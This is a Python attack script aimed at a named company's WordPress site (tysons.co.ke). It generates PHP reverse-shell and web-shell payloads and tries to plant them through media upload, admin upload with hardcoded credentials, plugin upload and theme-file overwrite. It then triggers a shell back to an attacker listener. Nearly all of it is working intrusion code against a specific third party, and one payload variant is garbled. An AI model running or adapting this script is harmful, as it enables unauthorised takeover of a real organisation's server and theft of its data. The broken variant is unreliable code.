#!/usr/bin/env python3
"""
Tysons Limited - PHP Reverse Shell via File Upload
"""

import requests
import sys
import time
import base64
import re
import socket
import subprocess
import threading
from urllib.parse import urljoin

class PHPReverseShell:
    def __init__(self, target_url, ip, port):
        self.target = target_url
        self.ip = ip
        self.port = port
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
        
    def create_php_shell(self):
        """Create PHP reverse shell code"""
        
        # Multiple reverse shell variants
        shells = [
            # Variant 1: Basic system shell
            f"""<?php
            system("bash -c 'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1'");
            ?>""",
            
            # Variant 2: PHP socket shell
            f"""<?php
            $ip='{self.ip}'; $port={self.port};
            $sock=fsockopen($ip,$port); 
            $proc=proc_open('/bin/sh -i', array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);
            ?>""",
            
            # Variant 3: Python reverse shell (if PHP disabled)
            f"""<?php
            $shell = 'python3 -c "import socket,subprocess,os;
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);
            s.connect((\\'{self.ip}\\',{self.port}));
            os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);
            subprocess.call([\\"/bin/sh\\",\\"-i\\"])"';
            system($shell);
            ?>""",
            
            # Variant 4: Perl reverse shell
            f"""<?php
            $shell = 'perl -e \'use Socket;
            $i=\\"{self.ip}\\";$p={self.port};
            socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));
            if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");
            open(STDOUT,">&S");open(STDERR,">&S");
            exec("/bin/sh -i");}}\'';
            system($shell);
            ?>""",
            
            # Variant 5: Base64 encoded shell (to bypass filters)
            f"""<?php
            $shell = base64_decode('cm0gL3RtcC9mOyBta2ZpZm8gL3RtcC9mOyBjYXQgL3RtcC9mIHwgL2Jpbi9zaCAtaSAyPiYxIHwgbmMg{eip} 2{port}8gPiAvdG1wL2Y=');
            system($shell);
            ?>""",
            
            # Variant 6: WebShell with command execution
            f"""<?php
            if(isset($_GET['cmd'])) {{
                echo '<pre>';
                system($_GET['cmd']);
                echo '</pre>';
            }}
            
            // Reverse shell trigger
            if(isset($_GET['reverse'])) {{
                system("bash -c 'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1'");
            }}
            ?>"""
        ]
        
        return shells
    
    def upload_shell(self, shell_code, filename=None):
        """Upload reverse shell via various methods"""
        
        if not filename:
            filename = f"shell_{int(time.time())}.php"
        
        # Method 1: REST API Media Upload
        try:
            files = {
                'file': (filename, shell_code, 'image/jpeg')
            }
            
            response = self.session.post(
                f"{self.target}/wp-json/wp/v2/media",
                files=files
            )
            
            if response.status_code in [201, 200]:
                data = response.json()
                shell_url = data.get('source_url')
                print(f"[+] Shell uploaded via REST API: {shell_url}")
                return shell_url
        except Exception as e:
            print(f"[-] REST API upload failed: {e}")
        
        # Method 2: Admin Media Upload (if we have credentials)
        try:
            # Admin credentials
            auth = ('esanya', 'password')  # Try with discovered creds
            
            files = {
                'async-upload': (filename, shell_code, 'application/x-php'),
                'html-upload': 'Upload',
                'action': 'upload-attachment',
                'post_id': '0'
            }
            
            response = self.session.post(
                f"{self.target}/wp-admin/async-upload.php",
                files=files,
                auth=auth
            )
            
            if response.status_code == 200:
                # Extract uploaded file URL
                match = re.search(r'(https?://[^\s"\']+\.php)', response.text)
                if match:
                    shell_url = match.group(1)
                    print(f"[+] Shell uploaded via admin: {shell_url}")
                    return shell_url
        except Exception as e:
            print(f"[-] Admin upload failed: {e}")
        
        # Method 3: Plugin Installation (if admin)
        try:
            # Install malicious plugin
            plugin_data = {
                'action': 'upload-plugin',
                '_wpnonce': self.get_nonce('plugin'),
                'pluginzip': shell_code
            }
            
            response = self.session.post(
                f"{self.target}/wp-admin/admin-ajax.php?action=upload",
                data=plugin_data,
                auth=auth
            )
            
            if response.status_code == 200:
                print(f"[+] Plugin installed successfully")
                return f"{self.target}/wp-content/plugins/shell/shell.php"
        except Exception as e:
            print(f"[-] Plugin upload failed: {e}")
        
        # Method 4: Theme File Edit (if admin)
        try:
            theme_editor_url = f"{self.target}/wp-admin/theme-editor.php"
            
            data = {
                'action': 'update',
                'file': 'index.php',
                'content': shell_code,
                'theme': 'listivo'
            }
            
            response = self.session.post(theme_editor_url, data=data, auth=auth)
            
            if response.status_code == 200:
                print(f"[+] Theme file modified")
                return f"{self.target}/wp-content/themes/listivo/index.php?reverse=1"
        except Exception as e:
            print(f"[-] Theme edit failed: {e}")
        
        # Method 5: Direct upload (if no auth)
        try:
            upload_urls = [
                f"{self.target}/wp-content/uploads/",
                f"{self.target}/wp-admin/admin-ajax.php?action=upload",
                f"{self.target}/wp-admin/upload.php",
                f"{self.target}/wp-admin/media-new.php",
            ]
            
            for upload_url in upload_urls:
                files = {'file': (filename, shell_code, 'image/jpeg')}
                response = self.session.post(upload_url, files=files)
                
                if response.status_code in [200, 201, 302]:
                    print(f"[+] Possible upload at: {upload_url}")
                    return upload_url
        except:
            pass
        
        return None
    
    def get_nonce(self, action):
        """Get WordPress nonce"""
        try:
            response = self.session.get(f"{self.target}/wp-admin/")
            if '_wpnonce' in response.text:
                match = re.search(f'name="_wpnonce" value="([^"]+)"', response.text)
                if match:
                    return match.group(1)
        except:
            pass
        return None
    
    def trigger_shell(self, shell_url):
        """Trigger the reverse shell"""
        
        print(f"[*] Triggering shell at: {shell_url}")
        print(f"[*] Listening on {self.ip}:{self.port}")
        
        # Trigger shell
        try:
            # Try GET trigger
            response = self.session.get(shell_url, timeout=2)
            print(f"[+] Shell triggered (GET): {response.status_code}")
            
            # Try POST trigger with cmd
            response = self.session.post(shell_url, data={'cmd': 'whoami'})
            if response.status_code == 200:
                print(f"[+] Shell response: {response.text[:100]}")
        except:
            pass
        
        # Also try with reverse parameter
        try:
            self.session.get(f"{shell_url}?reverse=1")
            print("[+] Reverse shell triggered!")
        except:
            pass

    def start_listener(self):
        """Start a netcat listener"""
        
        print(f"[*] Starting listener on {self.ip}:{self.port}")
        print("[*] Waiting for connection...")
        
        # Try using netcat
        try:
            subprocess.Popen(['nc', '-lvnp', str(self.port)], 
                           stdout=subprocess.DEVNULL, 
                           stderr=subprocess.DEVNULL)
            print("[+] Netcat listener started")
        except:
            # Fallback to Python listener
            self.python_listener()
    
    def python_listener(self):
        """Python reverse shell listener"""
        
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind((self.ip, self.port))
            s.listen(1)
            
            print(f"[*] Listening on {self.ip}:{self.port}")
            conn, addr = s.accept()
            
            print(f"[+] Connection from {addr}")
            
            while True:
                try:
                    cmd = input("\nShell> ")
                    if cmd.lower() in ['exit', 'quit']:
                        conn.send(b'exit\n')
                        break
                    
                    conn.send(cmd.encode() + b'\n')
                    output = conn.recv(10240).decode()
                    print(output)
                except:
                    break
                    
            conn.close()
            s.close()
            
        except Exception as e:
            print(f"[-] Listener error: {e}")
    
    def execute(self):
        """Main execution"""
        
        print("="*60)
        print("🎯 Tysons Limited - PHP Reverse Shell")
        print("="*60)
        print(f"Target: {self.target}")
        print(f"Listener: {self.ip}:{self.port}")
        print("="*60)
        
        # Create shells
        shells = self.create_php_shell()
        
        # Start listener in background
        listener_thread = threading.Thread(target=self.start_listener)
        listener_thread.daemon = True
        listener_thread.start()
        
        time.sleep(2)
        
        # Try each shell
        for i, shell_code in enumerate(shells, 1):
            print(f"\n[*] Trying shell variant {i}")
            
            filename = f"shell_{i}_{int(time.time())}.php"
            shell_url = self.upload_shell(shell_code, filename)
            
            if shell_url:
                print(f"[+] Shell uploaded successfully!")
                self.trigger_shell(shell_url)
                break
            
            time.sleep(2)
        
        # Keep script running
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[!] Exiting...")

# Execute
if __name__ == "__main__":
    # Replace with your IP and port
    attacker_ip = "0.0.0.0"  # Your public IP for remote, or 0.0.0.0 for local
    attacker_port = 4444
    
    shell = PHPReverseShell("https://www.tysons.co.ke/properties", attacker_ip, attacker_port)
    shell.execute()
